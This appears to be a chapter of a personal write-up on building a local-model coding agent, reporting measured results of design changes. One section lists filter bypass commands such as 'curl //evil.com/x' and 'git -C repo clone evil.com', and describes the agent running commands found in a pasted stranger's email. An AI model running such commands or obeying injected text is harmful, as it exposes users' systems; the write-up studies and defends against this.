# 3. Building an agent

*What made a local model more reliable at real work, and what only sounded good.*

[Back to the overview](../README.md)

An agent is a model that works in steps: it runs commands, reads files, checks the result and goes on. Mine runs on a 30B model (Muse Glimmer 1.5) with a 35B model (Qwen3.6-35B-A3B) on the second machine.

## What worked

### Put the hint beside the request, not in the tool description
Hints hidden in a long tool description weren't read: form letters stayed at 77% with or without them. The same kind of hint placed next to the request brought them to **97%**. Code picks the hint that fits, and it has to recognise casual wording too.

### Give the model a small tested helper instead of instructions
For calendar files, written instructions reached about 90%, but the model wrote its own program each time and took up to 15 minutes. A small module it can import got **8 of 8** right. PDF jobs went from 90% to 6 of 6, contacts from 77% to 6 of 6.

### Enforce rules in code, not in the prompt
My assistant keeps notes about me, and some were wrong. Rules in the prompt didn't stop that. Now each note must quote my own words, and code checks the quote. Wrong notes fell from **18 to 2** over 120 chats, and slightly more right facts were kept (48 instead of 46 of 57).

### Check a file the moment it is made
After a script writes a spreadsheet, code inspects it and adds what it finds to the script's output. Quality rose from 86.9% to **98.5%** over 10 pairs, and perfect workbooks from 1 to 8.

### Give the model its own earlier thinking back
My program dropped the model's reasoning between steps, a leftover from tuning for another model. Keeping it cut the time for the same 28 runs from 1,126 to **780 seconds**. Shorten old thinking once rather than at every step, or the server has to read the whole conversation again each time.

### Compare with other people's agents
The same model solved 30 of 30 tasks in my agent, in Pi and in OpenCode, but mine took 2,057 seconds against 1,458 and 1,476. Looking for the reason led to the lost thinking above. After the fix mine took about 1,190 seconds, with 29 of 30 solved.

### Cap the thinking of a model that overthinks
For Qwen3.6, a lower temperature (0.6) and a limit on thinking per step took the three hardest tasks from 9 of 12 in 2,084 seconds to **12 of 12 in 1,172**. I changed both together, so I can't say which one did it.

There is a floor, though. Weeks later I measured that on the second machine 60% of all the text Qwen3.6 wrote was thinking that ran into the limit of 5,000 tokens per step and was cut off. It looked like pure waste, so I cut the limit to 1,500. One small coding job finished in 359 seconds instead of 927, but three of the first four ran out of time, one of which it had solved before. With short thoughts the model took many more small steps and didn't arrive. The limit is back at 5,000.

**Try it:** when you shorten the thinking, count finished jobs, not seconds per step.

## What didn't work

| Idea | Result |
|---|---|
| More thinking per step | 4 against 4 solved on 11 hard tasks. On everyday work, medium effort was never worse in 9 pairs and took 55% less time |
| A team of four helpers | 0 of 8 against 8 of 8 for one agent. The helpers shared one machine and together wrote no faster than one alone (69 against 68 tokens per second). Helpers meant for the second machine never started, so this wasn't a fair test of teams |
| Asking the model how likely it is to succeed | No better than chance before a job (152 runs) |
| Several drafts and a vote | 70 of 74 votes were unanimous, and the slowest voter could cost two minutes |
| Tests written before the code | 9 of 12 against 12 of 12 without |
| Offering fewer tools | 29% less text to read, but no time saved, because the server keeps the tool list in its cache |
| Showing the sentence with the right value to correct an error | 45 of 60 repaired, against 52 of 60 with a plain "this is wrong". A paper had found the opposite with another model |
| Telling the model in the prompt not to change existing tests | 4 of 8 runs still did, against 2 of 8 without the warning |

## Make it run the command the request shows (built, then switched off)

A task said: set up a git server so that `git clone user@server:/git/server` works. The agent tested as root on localhost, wrote "verified end to end", and failed: the login in the request had never worked.

So a check without a model: take the commands the request shows, remember what makes each of them what it is (the login, the port, the file, the path), and look at everything the agent really ran. If a command never ran the way it stands there, say so once, before the answer.

| | Solved |
|---|---|
| With the check | 5 of 6 |
| Without it | 0 of 6 |

On six other hard tasks nothing was lost: 7 solved with the check against 5 without. Replayed over 116 recorded runs, it speaks in 9 of the 44 lost ones and in none of the 72 won ones.

The hard part was not the idea. A reviewer model went through it three times and found a hole each time:

1. Text the user never wrote counted as their words. A command hidden in an attached document, a forum post or an incident alert could have become something the agent was told to run.
2. Twenty-two ways round the filters (`curl //evil.com/x`, `git -C repo clone evil.com`, `ncat`, `echo 1 > //etc/hosts`, `git push -uf`), and a handful of ordinary local commands wrongly blocked.
3. A pasted line with a pipe and a few hundred spaces made the pattern scan in about n⁴ ways: 160 spaces already cost 0.23 s, enough to stall the loop.

**Why it is off now:** a command in a request isn't always yours. I pasted a stranger's mail and asked for a small program that counts its words. In 24 runs each, the agent started the command from that mail 13 times with this check and 10 times without. My rule, written before, said: no more than without. The gain on one hard task wasn't worth that. What I did about the 10 is on [page 6](6-safety-and-operations.md).

**Try it:** if you add a check like this, write down two lists first — commands that must pass and commands that must never be asked for — and keep them as tests. Mine holds 23 and 44 lines. And never let text from a page into anything that tells the agent what to run.

## Don't let a change delete the tests that were already there

Of 134 small jobs where the agent was asked to *add* a test, 4 rewrote the whole file and silently removed other people's tests. One lost thirteen of them.

The check again needs no model: remember each test file before the first edit, read it as Python afterwards, and name every test that is gone if nobody asked for that. Repeating the worst of those jobs three times, no run lost a test, and seven jobs in total passed both their own grader and a hidden one.

**Try it:** compare by test name and class, not by text. Two classes in one file may hold a test of the same name, and a `def test_x` inside a string is not a test.

## Is my agent program the weak point?

I gave 12 hard public tasks to Pi, another agent program, with exactly the same local model. Pi solved 7. The stored runs of my own agent averaged 2.8, which looked like a clear answer.

It wasn't. Half of those tasks were on the list *because* my agent had lost them. A fresh run on the same 12 solved 6. With 7 against 6 from one run each, the agent program isn't what holds the model back, and I copied nothing.

## Second opinions: useful as an alarm, not as a repair

A fresh reader that sees only the request and the change flagged 10 of 13 failed changes and just 1 of 7 good ones. But it named the real fault in only 2 of the 13. So it can say "look again" but not what to fix.

How good a reviewer is depends heavily on the model:

| Reviewer | Planted bugs found | Claims that were right |
|---|---|---|
| Muse Glimmer 1.5 30B | 6 of 6 | 21 of 29 |
| Qwen3.6-35B-A3B | 5 of 6 | 9 of 58 |
| Nemotron Cascade 3 | 1 of 6 | 2 of 77 |

**Try it:** before you trust an AI reviewer, give it a few programs with planted bugs and a few clean ones. Then make it prove each claim with a command that fails.

## "Done" often isn't

In 4 of 5 failed code changes I read closely, the agent reported success. It had tested what it thought of itself and missed a single condition in the request. In two other cases it tested a fast solution thoroughly and never wrote it to the file.

**Try it:** let code check that the promised file really changed, and check every condition of the request, not only the main one.
